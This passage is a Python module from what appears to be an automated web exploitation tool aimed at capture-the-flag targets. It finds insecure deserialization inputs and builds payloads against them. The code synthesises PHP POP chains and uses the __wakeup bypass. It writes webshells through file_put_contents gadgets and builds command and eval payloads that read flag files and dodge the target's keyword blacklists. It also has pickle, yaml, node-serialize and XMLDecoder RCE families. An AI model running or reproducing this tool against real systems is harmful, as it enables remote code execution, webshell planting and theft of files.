# -*- coding: utf-8 -*-
"""模块六: 反序列化 (DeserScanner)。

多语言输入点发现(源码指认/报错指纹): PHP/Python/Node/Java/Ruby/.NET
  PHP: __wakeup 绕过 + 字面量门禁 + 危险 sink(析构写文件/eval)当马用;
       POP 链 BFS 合成(魔术方法调用图) + session 序列化注入链
  Python: pickle/yaml 通用 RCE; Node: node-serialize 函数注入;
  Java: XMLDecoder 写马链; 通用载荷自带执行确认标记 → flag

修复项: 原版 _sess_inject 里 `for bm in re.finditer(...): pass` 之后
取循环变量泄漏值提取分支字面量 —— 已抽成 _last_str_eq_literal() 纯函数,
行为不变(取 unserialize 调用点之前最后一个 == '字面量' 比较), 白盒可测。
"""

from __future__ import annotations

import base64
import re
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass
from typing import Dict, List, Optional, Tuple
from urllib.parse import urljoin, urlparse

import requests

from ..ctx import Ctx
from ..events import Verdict, point_match
from ..htmlparse import HREF_RE
from ..http import make_query
from ..payloads import (CODE_READ_PHP, FLAG_CMD_PHPCLI, FLAG_CMD_PY,
                        FLAG_CMD_READERS, FLAG_DISCOVER_TPL, FLAG_FILES,
                        FLAG_READ_CMD, MARK, PHP_DIRECT, PHP_SHELL,
                        PROBE_PAYLOADS, PROBE_SIGS)
from ..sourceutils import (clean_deletion_units, coin_solve, flag_paths_from_read,
                           mine_filter_words, static_expr_len, unpack_archive)
from ..wordlists import ARCHIVES, DESER_PARAM_NAMES

# unserialize 输入点: 直接 unserialize($_GET['x']) 与两段式 $v=$_GET['x']; unserialize($v)
UNSER_DIRECT_RE = re.compile(
    r"unserialize\s*\(\s*@?\$_(GET|POST|REQUEST|COOKIE)\s*\[\s*['\"](\w+)['\"]\s*\]",
    re.I)
ASSIGN_TAIN_RE = re.compile(
    r"\$(\w+)\s*=\s*@?\$_(GET|POST|REQUEST|COOKIE)\s*\[\s*['\"](\w+)['\"]\s*\]",
    re.I)
UNSER_VAR_RE = re.compile(r"unserialize\s*\(\s*@?\$(\w+)", re.I)
CLASS_HEAD_RE = re.compile(r"\bclass\s+(\w+)(?:\s+extends\s+[\w\\]+)?\s*\{")
PROP_RE = re.compile(
    r"^\s*(public|private|protected)?\s*(?:static\s+)?\$(\w+)\s*(?:=\s*([^;]+))?\s*;",
    re.M | re.I)
METHOD_RE = re.compile(r"function\s+(\w+)\s*\([^)]*\)\s*\{")
# 魔术方法里的字面量门禁: $this->prop == 'x' / != 123 —— 取该字面量即可过检查
GATE_STR_RE = re.compile(r"\$this->(\w+)\s*(!==|===|!=|==)\s*['\"]([^'\"]*)['\"]")
GATE_NUM_RE = re.compile(r"\$this->(\w+)\s*(!==|===|!=|==)\s*(\d+)\b")
# 魔术方法里的危险 sink: 析构里写文件/eval/执行命令的类可直接当马用
# 普通方法里的读 sink: __destruct 按 $this->op 分派 → process/read 读文件
GADGET_READ_RE = re.compile(
    r"(?:file_get_contents|readfile|highlight_file|show_source)\s*\(\s*\$this->(\w+)"
    r"|(?:include|require)(?:_once)?\s*\(\s*\$this->(\w+)")
# 可见字符校验(is_valid 逐字符 ord 范围检查) → 序列化载荷须去 NUL(public 形态)
PRINTABLE_GUARD_RE = re.compile(r"ord\s*\(\s*\$\w+\s*\[")
# 读 sink 的目标文件候选(flag.php 类源码文件常在 web 根)
FLAG_READ_FILES = ["flag.php", "/flag", "flag", "/flag.txt",
                   "/var/www/html/flag.php", "/flag.php"]
GADGET_WRITE_RE = re.compile(
    r"file_put_contents\s*\(\s*\$this->(\w+)\s*,\s*\$this->(\w+)", re.I)
GADGET_CODE_RE = re.compile(r"\b(eval|assert)\s*\(\s*\$this->(\w+)")
GADGET_CMD_RE = re.compile(
    r"\b(system|passthru|exec|shell_exec|popen|proc_open)\s*\(\s*\$this->(\w+)")
# 魔术方法里的命令/代码黑名单: preg_match('/bad|words/i', $this->prop)
FILTER_PREG_RE = re.compile(
    r"preg_match\s*\(\s*['\"]([^'\"]+)['\"]\s*,\s*\$this->(\w+)", re.I)
# POP 链终点: 方法体里出现读 flag/执行类 sink
POP_WIN_RE = re.compile(
    r"file_get_contents|readfile|show_source|highlight_file|readgzfile|fpassthru"
    r"|\bsystem\s*\(|\bexec\s*\(|passthru|shell_exec|\bpopen\s*\(|proc_open"
    r"|\beval\s*\(|\bassert\s*\(|\binclude\b|\brequire\b|\$flag", re.I)

# ── 多语言反序列化面 ──
# 源文件后缀 → 语言(决定用哪套入口/参数/载荷族; 后缀不明时全语言都试)
EXT_LANG = [
    ("php", re.compile(r"\.(?:php\d?|phtml|phar|inc)$", re.I)),
    ("python", re.compile(r"\.(?:py|pyw)$", re.I)),
    ("node", re.compile(r"\.(?:js|mjs|cjs|ts)$", re.I)),
    ("ruby", re.compile(r"\.(?:rb|rake)$", re.I)),
    ("java", re.compile(r"\.(?:java|jsp|jspx)$", re.I)),
    ("dotnet", re.compile(r"\.(?:cs|aspx|ashx|asmx)$", re.I)),
]
# 语言 → 反序列化调用特征
LANG_SINK_RE = {
    "php": re.compile(r"\bunserialize\s*\(", re.I),
    "python": re.compile(
        r"\b(?:pickle|cPickle|_pickle|marshal)\.loads?\s*\(|\byaml\.(?:load|unsafe_load|full_load)\s*\(|jsonpickle\.decode", re.I),
    "node": re.compile(
        r"\bunserialize\s*\(|node-serialize|funcster|serialize-javascript", re.I),
    "ruby": re.compile(r"Marshal\.(?:load|restore)|YAML\.load|Psych\.load", re.I),
    "java": re.compile(
        r"\.readObject\s*\(|ObjectInputStream|XMLDecoder|XStream|fromXML|SnakeYAML|JSON\.parseObject|enableDefaultTyping", re.I),
    "dotnet": re.compile(
        r"BinaryFormatter|LosFormatter|ObjectStateFormatter|NetDataContractSerializer|JavaScriptSerializer", re.I),
}
# 语言 → 请求参数取值点 [(正则, 默认 method, method捕获组)]; method 组优先
LANG_PARAM_RE = {
    "php": [(re.compile(
        r"\$_(GET|POST|REQUEST|COOKIE)\s*\[\s*['\"](\w+)['\"]\s*\]", re.I),
        "GET", 1, 2)],
    "python": [
        (re.compile(r"request\.(?:args|values)\.get\(\s*['\"](\w+)['\"]", re.I),
         "GET", 0, 1),
        (re.compile(r"request\.(?:args|values)\[\s*['\"](\w+)['\"]\s*\]", re.I), "GET", 0, 1),
        (re.compile(r"request\.(?:form|json|data|files)\.get\(\s*['\"](\w+)['\"]", re.I),
         "POST", 0, 1),
        (re.compile(r"request\.(?:form|json|data|files)\[\s*['\"](\w+)['\"]\s*\]", re.I),
         "POST", 0, 1),
    ],
    "node": [
        (re.compile(r"\breq\.(?:query|params)\.(\w+)", re.I), "GET", 0, 1),
        (re.compile(r"\breq\.(?:query|params)\[\s*['\"](\w+)['\"]\s*\]", re.I), "GET", 0, 1),
        (re.compile(r"\breq\.body\.(\w+)", re.I), "POST", 0, 1),
        (re.compile(r"\breq\.body\[\s*['\"](\w+)['\"]\s*\]", re.I), "POST", 0, 1),
    ],
    "ruby": [(re.compile(r"\bparams\[\s*[:'\"](\w+)", re.I), "POST", 0, 1)],
    "java": [
        (re.compile(r"\.getParameter\s*\(\s*['\"](\w+)['\"]\s*\)", re.I), "GET", 0, 1),
        (re.compile(r"\bRequest\[\s*['\"](\w+)['\"]\s*\]", re.I), "GET", 0, 1),
    ],
    "dotnet": [(re.compile(r"\bRequest\[\s*['\"](\w+)['\"]\s*\]", re.I), "GET", 0, 1)],
}


def last_branch_literal(text: str, upto: int) -> str:
    """取 text[:upto] 里最后一个 `== 'word'` 比较的字面量(分支判定词)。

    原版靠 for 循环变量泄漏取值, 此处抽成纯函数; 无匹配返回空串。"""
    last: Optional[str] = None
    for m in re.finditer(r"==\s*['\"](\w+)['\"]", text[:upto] if upto > 0 else ""):
        last = m.group(1)
    return last or ""


def resp_diff(a: Optional[requests.Response], b: Optional[requests.Response]) -> bool:
    """deser 模块内的响应差分(与 sqli 同语义, 就近实现避免跨模块 import)。"""
    if a is None or b is None:
        return a is not b
    if a.status_code != b.status_code:
        return True
    return (a.text or "") != (b.text or "")


@dataclass
class DPayload:
    """反序列化载荷: lang 决定打哪类 sink, enc=both 附带 base64 形态
    (应对 pickle.loads(base64.b64decode(...)) 之类包装), write 型带跟进路径。"""
    lang: str            # php / python / node / java
    label: str
    value: str
    enc: str = "raw"     # raw | both
    follow: str = ""     # write 型: 落盘后的访问路径
    kind: str = "obj"    # obj | write | write-shell


class DeserScanner:
    """多语言反序列化: 输入点发现(源码指认/报错指纹) + 按语言构造通用载荷。
    不绑具体题, 各语言都用通用打法:
      PHP     — __wakeup 虚报属性个数绕过(CVE-2016-7124) + __destruct 字面量门禁取值
                + 危险 sink 挖掘(file_put_contents/eval/system 型析构 → 直接当马用);
      Python  — pickle __reduce__ 任意表达式 / yaml !!python/object/apply RCE;
      Node    — node-serialize `_$$ND_FUNC$$_` 函数注入 RCE;
      Java    — XMLDecoder 写 webshell 链; 其余(ysoserial gadget 类)报入口+提示;
      Ruby/.NET — 探针确认入口 + 手工提示。
    所有载荷自带执行确认标记(回显 OK7f3a 即代码真跑) + flag 读取。"""
    name = "deser"
    label = "反序列化"

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg
        self.origin = "{0.scheme}://{0.netloc}/".format(urlparse(self.cfg.url))
        self.reported: set = set()

    # ---------- 主流程 ----------
    def run(self) -> None:
        self.deep(None)

    def deep(self, points: Optional[List[str]] = None) -> None:
        self._bootstrap_sources()
        self._sess_inject()
        if self.ctx.stopped:
            return
        sinks = self._find_sinks()
        if points:
            total = len(sinks)
            sinks = [s for s in sinks
                     if point_match(points, f"{s[0]} {s[2]} 参数 {s[1]}")]
            self.log.info(f"反序列化定点过滤: 剩 {len(sinks)}/{total} 输入点")
        classes = self._mine_classes()
        langs = sorted({lang for s in sinks for lang in s[3]}) or ["?"]
        self.log.info(f"反序列化: 输入点 {len(sinks)} 个({'/'.join(langs)}), "
                      f"可构造类 {len(classes)} 个")
        if not sinks:
            self.log.detail("未发现反序列化输入点(源码无痕迹、探针无报错指纹); "
                            "源码在备份包里可先跑 read 模块")
            return
        payloads = self._build_payloads(classes)
        if not payloads:
            self.log.detail("没有可自动利用的载荷(源码里没挖到类/危险 sink); "
                            "Java gadget 类建议 ysoserial, .NET 建议 ysoserial.net 手工跟")
            return
        self._fire(sinks, payloads, classes)

    # ---------- v2 probe: 轻量通道判定 ----------
    def probe(self) -> List[Verdict]:
        """纯静态: 收源码面(_bootstrap_sources, 语料已有时零请求) + 挖 sink。
        alive=True 表示"输入点被源码指认", 载荷反应 deep 才验证。"""
        self._bootstrap_sources()
        sinks = self._find_sinks()
        return [Verdict(
            self.name, f"{m} {s} 参数 {p}",
            "sink:" + "+".join(sorted(ls)), True,
            "源码指认反序列化输入点(_find_sinks 已同步上报 finding)",
            "静态判定, deep 发载荷矩阵验证")
            for m, p, s, ls in sinks[:8]]

    def _bootstrap_sources(self) -> None:
        """单独跑 -m deser 时语料为空: 自己收源码面——
        ① 首页 + 链出的脚本页(源码常直接渲染在页面上/highlight_file 着色视图,
           add_source 会归一化); ② 常见备份包。全量跑时 read 已备好语料, 直接跳过。"""
        if self.ctx.sources:
            return
        home = self.ctx.cached(self.cfg.url)
        if home is not None:
            self.ctx.add_source(self.cfg.url, home.text or "")
            urls = []
            for m in HREF_RE.finditer(home.text or ""):
                u = urljoin(self.cfg.url, m.group(1).strip()).split("#")[0]
                if (urlparse(u).netloc == urlparse(self.cfg.url).netloc
                        and re.search(r"\.(?:php\d?|phtml|py|js|jsp|aspx?|rb)(?:$|\?)", u)
                        and u != self.cfg.url):
                    urls.append(u)
            # 叶子页(无查询串)优先, 限 8: 隐藏入口常是裸脚本页
            urls = sorted(dict.fromkeys(urls), key=lambda u: ("?" in u, len(u)))
            for u in urls[:8]:
                if self.ctx.stopped:
                    return
                r = self.ctx.get(u)
                if r is not None and r.status_code < 400:
                    self.ctx.add_source(u, r.text or "")
        for p in ARCHIVES[:8]:
            if self.ctx.stopped:
                return
            u = urljoin(self.origin, p.lstrip("/"))
            r = self.ctx.get(u)
            if r is None or r.status_code != 200 or not r.content:
                continue
            for name, raw in unpack_archive(p, r.content):
                self.ctx.add_source(
                    f"{u}!{name}", raw.decode("utf-8", errors="replace"))

    # ---------- 输入点发现 ----------
    def _source_url(self, name: str) -> str:
        """源码条目名 → 对应 URL(备份包里的 game.php → http://host/game.php)。
        只映射干净文件名; 名字带杂符(如 LFI 探针串 resource=index.php)不猜 URL。"""
        if name.startswith("http") and "!" not in name:
            return name.split("#")[0]
        part = name.split("!")[-1]
        base = part.split("?")[0].rsplit("/", 1)[-1]
        if re.fullmatch(r"[\w.\-]+", base) and re.search(
                r"\.(?:php\d?|phtml|phar|inc|py|js|mjs|cjs|ts|rb|java|jsp|cs|aspx)$",
                base, re.I):
            return urljoin(self.origin, base)
        return ""

    @staticmethod
    def _langs_of(name: str, text: str) -> List[str]:
        """源码文件 → 反序列化语言面: 后缀定语言, 后缀不明按调用特征认。"""
        base = name.split("!")[-1].split("?")[0].rsplit("/", 1)[-1]
        for lang, rx in EXT_LANG:
            if rx.search(base):
                return [lang]
        return [lang for lang, rx in LANG_SINK_RE.items() if rx.search(text)]

    def _find_sinks(self) -> List[Tuple[str, str, str, frozenset]]:
        """返回 [(method, param, sample_url, langs)]; method: GET/POST/COOKIE。"""
        sinks: List[Tuple[str, str, str, frozenset]] = []
        seen: Dict[Tuple[str, str, str], int] = {}

        def add(method: str, param: str, sample: str, lang: str, kind: str) -> None:
            key = (method, param, sample)
            if key in seen:
                s = sinks[seen[key]]
                sinks[seen[key]] = (s[0], s[1], s[2], s[3] | frozenset([lang]))
                return
            seen[key] = len(sinks)
            sinks.append((method, param, sample, frozenset([lang])))
            self.ctx.add_finding(
                self.label, "sink",
                f"反序列化输入点({lang}/{kind}): {param} @ {sample}")

        # 1) 源码精确指认: 只挖"真有反序列化调用"的文件, 免得普通 PHP 路由参数全成候选
        for name, text in self.ctx.sources.items():
            hint = self._source_url(name) or self.cfg.url
            # 语言面: 后缀定语言(只决定用哪套正则), 调用特征才决定挖不挖
            langs = [l for l in (self._langs_of(name, text) or list(LANG_SINK_RE))
                     if LANG_SINK_RE[l].search(text)]
            if not langs:
                continue
            if "php" in langs:
                # unserialize 直接传参 / 两段式赋值(含 base64_decode 之类包装的精确形态)
                hits = [(m.group(1), m.group(2)) for m in UNSER_DIRECT_RE.finditer(text)]
                varmap = {m.group(1): (m.group(2), m.group(3))
                          for m in ASSIGN_TAIN_RE.finditer(text)}
                for vm in UNSER_VAR_RE.finditer(text):
                    src = varmap.get(vm.group(1))
                    if src:
                        hits.append(src)
                for method, param in hits:
                    m = method.upper()
                    add("COOKIE" if m == "COOKIE" else ("POST" if m == "POST" else "GET"),
                        param, hint, "php", "源码")
            # 各语言通用: 文件里所有请求参数取值点(unserialize(pickle.loads(包装形态也兜得住)
            for lang in langs:
                for rx, defm, mg, pg in LANG_PARAM_RE.get(lang, []):
                    for m in rx.finditer(text):
                        method = (m.group(mg) or "").upper() if mg else defm
                        param = m.group(pg) or ""
                        if param:
                            add(method or defm, param, hint, lang, "源码")
        if sinks:
            return sinks

        # 2) 无源码兜底: 各语言畸形序列化串探针 → 报错指纹
        home = self.ctx.cached(self.cfg.url)
        base_low = ((home.text if home is not None else "") or "").lower()

        def job(param: str):
            out = []
            for plang, probe in PROBE_PAYLOADS.items():
                lang = "python" if plang == "yaml" else plang
                for method in ("GET", "POST"):
                    r = (self.ctx.get(make_query(self.cfg.url, param, probe))
                         if method == "GET"
                         else self.ctx.post(self.cfg.url, data={param: probe}))
                    if r is None or r.status_code >= 400:
                        continue
                    low = (r.text or "").lower()
                    if (any(s in low for s in PROBE_SIGS[plang])
                            and not any(s in base_low for s in PROBE_SIGS[plang])):
                        out.append((method, param, self.cfg.url, lang, "报错指纹"))
                        break
            return out

        with ThreadPoolExecutor(max_workers=self.cfg.threads) as ex:
            for got in ex.map(job, DESER_PARAM_NAMES):
                for it in got:
                    add(*it)
        return sinks

    # ---------- 源码辅助: 类/属性/门禁挖掘 ----------
    @staticmethod
    def _brace_block(text: str, start: int) -> Optional[str]:
        """text[start] 为 '{' 时返回其配对花括号内部文本。"""
        if start >= len(text) or text[start] != "{":
            return None
        depth = 0
        for i in range(start, min(len(text), start + 8000)):
            if text[i] == "{":
                depth += 1
            elif text[i] == "}":
                depth -= 1
                if depth == 0:
                    return text[start + 1:i]
        return None

    def _mine_classes(self) -> List[Dict]:
        """从源码语料挖类: 属性表 + 全部方法体(POP 链目标类常只有 __toString/
        __call/__clone 之类, 不带 __destruct, 不能只留析构类)。"""
        out: List[Dict] = []
        seen = set()
        for text in self.ctx.sources.values():
            for m in CLASS_HEAD_RE.finditer(text):
                name = m.group(1)
                if name in seen:
                    continue
                body = self._brace_block(text, m.end() - 1)
                if body is None:
                    continue
                methods: Dict[str, str] = {}
                for mm in METHOD_RE.finditer(body):
                    mb = self._brace_block(body, mm.end() - 1)
                    if mb is not None:
                        methods[mm.group(1)] = mb
                magics = {k: v for k, v in methods.items() if k.startswith("__")}
                if not magics:
                    continue
                seen.add(name)
                props: Dict[str, Tuple[str, str]] = {}
                for pm in PROP_RE.finditer(body):
                    vis = (pm.group(1) or "public").lower()
                    props[pm.group(2)] = (vis, (pm.group(3) or "").strip())
                out.append({"name": name, "props": props, "magics": magics,
                            "methods": methods})
                if len(out) >= 10:
                    return out
        return out

    @staticmethod
    def _gates(cls: Dict) -> Dict[str, List[object]]:
        """字面量门禁 → 能过检查的取值候选(本类型 + 跨类型变体)。
        严格比较重置陷阱: if($this->op === "2") $this->op = "1"; 后续
        松散分派 op == "2" 要的是 整数 2(=== 不等但 == 相等)——
        每个门禁同时给 字符串/数字 两种形态, 各发一载荷。"""
        vals: Dict[str, List[object]] = {}

        def put(prop: str, v: object) -> None:
            lst = vals.setdefault(prop, [])
            if v not in lst:
                lst.append(v)

        for magic in ("__destruct", "__toString", "__wakeup", "__unserialize"):
            body = cls["magics"].get(magic) or ""
            for m in GATE_STR_RE.finditer(body):
                lit = m.group(3)
                put(m.group(1), lit)
                if re.fullmatch(r"\d+", lit):
                    put(m.group(1), int(lit))
            for m in GATE_NUM_RE.finditer(body):
                put(m.group(1), int(m.group(3)))
                put(m.group(1), m.group(3))
        return vals

    @staticmethod
    def _default(v: str) -> Optional[object]:
        v = (v or "").strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in "'\"":
            return v[1:-1]
        if re.fullmatch(r"-?\d+", v):
            return int(v)
        return None

    # ---------- 载荷构造 ----------
    @staticmethod
    def _php_str(s: str) -> str:
        b = s.encode("utf-8", "surrogateescape")
        return 's:%d:"%s";' % (len(b), s)

    def _obj(self, cls: Dict, values: Dict[str, object], ncount: int,
             public_only: bool = False) -> str:
        """public_only=True: 全部属性按 public 键名序列化(可见字符校验形态,
        is_valid 逐字符 ord 检查会拒掉 protected/private 的 NUL 前缀)。"""
        parts = []
        for name, (vis, _) in cls["props"].items():
            if name not in values:
                continue
            v = values[name]
            if public_only:
                vis = "public"
            if vis == "private":
                key = "\x00%s\x00%s" % (cls["name"], name)
            elif vis == "protected":
                key = "\x00*\x00%s" % name
            else:
                key = name
            val = ("i:%d;" % v) if isinstance(v, int) else self._php_str(str(v))
            parts.append(self._php_str(key) + val)
        return 'O:%d:"%s":%d:{%s}' % (len(cls["name"]), cls["name"], ncount,
                                      "".join(parts))

    @staticmethod
    def _filter_words(cls: Dict) -> Dict[str, List[str]]:
        """preg_match('/bad|words/i', $this->prop) 型黑名单 → {prop: [禁用词]}。
        命令/代码取值避开这些子串, 否则 __destruct 的过滤直接把载荷废掉。"""
        out: Dict[str, List[str]] = {}
        body = "\n".join(cls["magics"].values())
        for m in FILTER_PREG_RE.finditer(body):
            pat, prop = m.group(1), m.group(2)
            dm = re.match(r"^(.)(.*)\1[a-z]*$", pat)     # 分隔符三明治 /..../i
            core = dm.group(2) if dm else pat
            for w in core.split("|"):
                w = re.sub(r"[\\^$.*+?()\[\]{}|/]", "", w).strip().lower()
                if w:
                    out.setdefault(prop, []).append(w)
        return out

    def _gadget_values(self, cls: Dict) -> List[Tuple[str, Dict[str, str], str, str]]:
        """魔术方法里的危险 sink → 当马用的属性取值:
        file_put_contents($this->f, $this->d) → 写 webshell 后跟进访问;
        eval($this->x)/system($this->x) → 属性直接塞 flag 读取代码/命令。
        命令取值过一遍源码里的 preg_match 黑名单: cat 系被禁就换 head/sort 等读法,
        再补一条"非常规路径发现"命令(flag 常藏根目录怪路径, 标准路径读不到)。"""
        out = []
        body = "\n".join(cls["magics"].values())
        filters = self._filter_words(cls)
        m = GADGET_WRITE_RE.search(body)
        if m:
            fprop, dprop = m.group(1), m.group(2)
            out.append(("write-direct",
                        {fprop: "oneshot_deser.php", dprop: PHP_DIRECT.decode()},
                        "write", "oneshot_deser.php"))
            out.append(("write-shell",
                        {fprop: "oneshot_deser.php", dprop: PHP_SHELL.decode()},
                        "write-shell", "oneshot_deser.php"))
        m = GADGET_CODE_RE.search(body)
        if m:
            eprop, code = m.group(2), CODE_READ_PHP
            if not any(w in code.lower() for w in filters.get(eprop, [])):
                out.append(("eval-gate", {eprop: code}, "obj", ""))
        m = GADGET_CMD_RE.search(body)
        if m:
            prop = m.group(2)
            blocked = filters.get(prop, [])

            def ok(cmd: str) -> bool:
                return not any(w in cmd.lower() for w in blocked)

            plains, discs = [], []
            for tpl in FLAG_CMD_READERS:
                if ok(tpl % FLAG_FILES):
                    plains.append(tpl % FLAG_FILES)
                disc = FLAG_DISCOVER_TPL % (tpl % '"$f"')
                if ok(disc):
                    discs.append(disc)
            for i, c in enumerate(plains[:3]):
                out.append(("cmd-read%d" % (i + 1),
                            {prop: "echo %s;%s" % (MARK, c)}, "obj", ""))
            if discs:
                out.append(("cmd-discover",
                            {prop: "echo %s;%s" % (MARK, discs[0])}, "obj", ""))
            for tag, c in (("cmd-python3", FLAG_CMD_PY), ("cmd-php", FLAG_CMD_PHPCLI)):
                if ok(c):
                    out.append((tag, {prop: "echo %s;%s" % (MARK, c)}, "obj", ""))
        # 普通方法里的读 sink(析构按门禁属性分派调用):
        # __destruct -> process() if($this->op=="2") -> read() file_get_contents($this->f)
        # 读属性直塞 flag 候选路径, 门禁值由 base(门禁候选)带上
        for mb in cls["methods"].values():
            m = GADGET_READ_RE.search(mb)
            if not m:
                continue
            rprop = m.group(1) or m.group(2)
            for i, f in enumerate(FLAG_READ_FILES[:4]):
                out.append((f"read-dispatch{i}", {rprop: f}, "obj", ""))
            break
        return out

    # ---------- POP 链合成(多类魔术方法调用图) ----------
    @staticmethod
    def _pop_edges(body: str) -> List[Dict]:
        """方法体 → 控制转移边: 触发别的对象的魔术方法时, 目标对象放在哪个槽位。
        全部是 PHP 语义: 串接/回显→__toString; (obj)()→__invoke;
        obj->m(...)(目标缺 m)→__call(实参记来源); isset(obj->x)(目标缺 x)→__isset;
        clone obj→__clone; 读缺属性→__get; $var[i] 形参按实参槽透传。"""
        edges: List[Dict] = []
        isset_spans: List[Tuple[int, int]] = []   # isset/empty(...) 内的属性访问走 __isset, 不是 __get

        def args_of(argstr: str) -> Dict[int, Tuple[str, object]]:
            out: Dict[int, Tuple[str, object]] = {}
            for i, p in enumerate(a.strip() for a in argstr.split(",")):
                if not p:
                    continue
                m = re.match(r"\$this->(\w+)$", p)
                if m:
                    out[i] = ("prop", m.group(1))
                    continue
                m = re.match(r"\$\w+\[(\d+)\]$", p)
                if m:
                    out[i] = ("arg", int(m.group(1)))
            return out

        def add(e: Dict) -> None:
            if e not in edges:
                edges.append(e)

        for m in re.finditer(r"(?:echo|print)[^;]*?\$this->(\w+)", body):
            add({"to": "__toString", "bind": ("prop", m.group(1))})
        for m in re.finditer(r"\.\s*\$this->(\w+)", body):
            add({"to": "__toString", "bind": ("prop", m.group(1))})
        for m in re.finditer(r"\(\s*\$this->(\w+)\s*\)\s*\(", body):
            add({"to": "__invoke", "bind": ("prop", m.group(1))})
        for m in re.finditer(r"\(\s*\$\w+\[(\d+)\]\s*\)\s*\(", body):
            add({"to": "__invoke", "bind": ("arg", int(m.group(1)))})
        for m in re.finditer(r"\$this->(\w+)->(\w+)\s*\(([^;]*)\)", body):
            add({"to": ("call", m.group(2)), "bind": ("prop", m.group(1)),
                 "args": args_of(m.group(3))})
        for m in re.finditer(r"\$\w+\[(\d+)\]->(\w+)\s*\(([^;]*)\)", body):
            add({"to": ("call", m.group(2)), "bind": ("arg", int(m.group(1))),
                 "args": args_of(m.group(3))})
        for m in re.finditer(r"(?:isset|empty)\s*\(\s*\$this->(\w+)->(\w+)", body):
            add({"to": "__isset", "bind": ("prop", m.group(1)), "miss": m.group(2)})
            isset_spans.append((m.start(), m.end()))
        for m in re.finditer(r"(?:isset|empty)\s*\(\s*\$\w+\[(\d+)\]->(\w+)", body):
            add({"to": "__isset", "bind": ("arg", int(m.group(1))), "miss": m.group(2)})
            isset_spans.append((m.start(), m.end()))
        for m in re.finditer(r"clone\s+\$this->(\w+)", body):
            add({"to": "__clone", "bind": ("prop", m.group(1))})
        for m in re.finditer(r"clone\s+\$\w+\[(\d+)\]", body):
            add({"to": "__clone", "bind": ("arg", int(m.group(1)))})
        # __get 只认真属性访问: \b 阻断回溯——没有它, $this->wrap->go( 会在 \w+ 处
        # 回退成 'g' 后让 (?!\() 通过, 凭空多出一条 miss='g' 的假边;
        # isset/empty 内的访问已由上面的 __isset 边认领, 不再重复补 __get
        for m in re.finditer(r"\$this->(\w+)->(\w+)\b(?!\s*\()", body):
            if any(a <= m.start() < b for a, b in isset_spans):
                continue
            add({"to": "__get", "bind": ("prop", m.group(1)), "miss": m.group(2)})
        return edges

    def _pop_find(self, classes: List[Dict]) -> List[Tuple[List, List]]:
        """BFS 找控制链: __destruct/__wakeup 为入口(免费触发), 沿转移边走到
        "方法体含 flag sink"的节点; 返回 [(节点列表, 边列表)], 最多 3 条。"""
        byname = {c["name"]: c for c in classes}
        graph = {(c["name"], mn): mb for c in classes
                 for mn, mb in c["methods"].items()}
        parent: Dict[Tuple[str, str], Tuple] = {}
        seen: set = set()
        queue: List[Tuple[Tuple[str, str], int]] = []
        for c in classes:
            for mname in ("__destruct", "__wakeup"):
                n = (c["name"], mname)
                if mname in c["magics"] and n not in seen:
                    seen.add(n)
                    queue.append((n, 0))
        wins: List[Tuple[str, str]] = []
        pos = 0
        while pos < len(queue) and len(wins) < 3:
            node, depth = queue[pos]
            pos += 1
            body = graph.get(node, "")
            if POP_WIN_RE.search(body):
                wins.append(node)
                continue
            if depth >= 6:
                continue
            for edge in self._pop_edges(body):
                for tname, tcls in byname.items():
                    to = edge["to"]
                    tmethod = None
                    if isinstance(to, tuple):
                        mname = to[1]
                        if mname in tcls["methods"]:
                            tmethod = mname
                        elif "__call" in tcls["magics"]:
                            tmethod = "__call"
                    elif to in tcls["magics"] and edge.get("miss") not in tcls["props"]:
                        tmethod = to
                    if tmethod is None:
                        continue
                    nxt = (tname, tmethod)
                    if nxt in seen:
                        continue
                    seen.add(nxt)
                    parent[nxt] = (node, edge)
                    queue.append((nxt, depth + 1))
        out = []
        for win in wins:
            nodes: List[Tuple[str, str]] = [win]
            edges: List[Dict] = []
            cur = win
            while cur in parent:
                prev, edge = parent[cur]
                nodes.append(prev)
                edges.append(edge)
                cur = prev
            nodes.reverse()
            edges.reverse()
            out.append((nodes, edges))
        return out

    def _pop_build(self, nodes: List[Tuple[str, str]], edges: List[Dict],
                   classes: List[Dict]) -> Optional[str]:
        """链 → 嵌套对象图 → PHP 序列化串。__call 实参槽($var[i])由调用点的属性
        喂入: 构造时把下一层对象放进调用者对象的对应属性。"""
        byname = {c["name"]: c for c in classes}
        objs = [{"class": n[0], "props": {}} for n in nodes]
        pending = None      # (调用者对象下标, 实参来源表)
        for k, edge in enumerate(edges):
            bind = edge["bind"]
            if bind[0] == "prop":
                objs[k]["props"][bind[1]] = objs[k + 1]
            else:
                if pending is None:
                    return None
                caller, sources = pending
                src = sources.get(bind[1])
                if not src or src[0] != "prop":
                    return None
                objs[caller]["props"][src[1]] = objs[k + 1]
            if isinstance(edge["to"], tuple):
                pending = (k, edge.get("args", {}))
        return self._pop_ser(objs[0], byname)

    def _pop_ser(self, obj: Dict, byname: Dict[str, Dict]) -> str:
        cls = byname.get(obj["class"]) or {"props": {}}
        parts = []
        for pname, val in obj["props"].items():
            vis = (cls["props"].get(pname) or ("public", ""))[0]
            if vis == "private":
                key = "\x00%s\x00%s" % (obj["class"], pname)
            elif vis == "protected":
                key = "\x00*\x00%s" % pname
            else:
                key = pname
            parts.append(self._php_str(key) + self._php_val(val, byname))
        return 'O:%d:"%s":%d:{%s}' % (len(obj["class"]), obj["class"],
                                      len(parts), "".join(parts))

    def _php_val(self, v, byname) -> str:
        if isinstance(v, dict):
            return self._pop_ser(v, byname)
        if isinstance(v, int):
            return "i:%d;" % v
        return self._php_str(str(v))

    def _pop_payloads(self, classes: List[Dict]) -> List[DPayload]:
        out = []
        for nodes, edges in self._pop_find(classes):
            if not edges:
                continue        # 0 边 win(析构直读 flag)走单对象载荷, 不重复报
            ser = self._pop_build(nodes, edges, classes)
            if not ser:
                continue
            label = "pop/" + "->".join(n[0] for n in nodes)
            out.append(DPayload("php", label, ser))
            steps = [f"{nodes[0][0]}.{nodes[0][1]}"]
            for edge, node in zip(edges, nodes[1:]):
                trig = edge["to"] if isinstance(edge["to"], str) else "__call"
                steps.append(f"-[{trig}]-> {node[0]}.{node[1]}")
            self.ctx.add_finding(
                self.label, "deser", "POP 链构造: " + " ".join(steps),
                payload=ser)
        return out

    # ---------- session 序列化注入(extract + 删除型过滤) ----------
    SESS_READ_TARGETS = [
        "/proc/1/cmdline", "/proc/self/cmdline", "/proc/1/environ", "/start.sh",
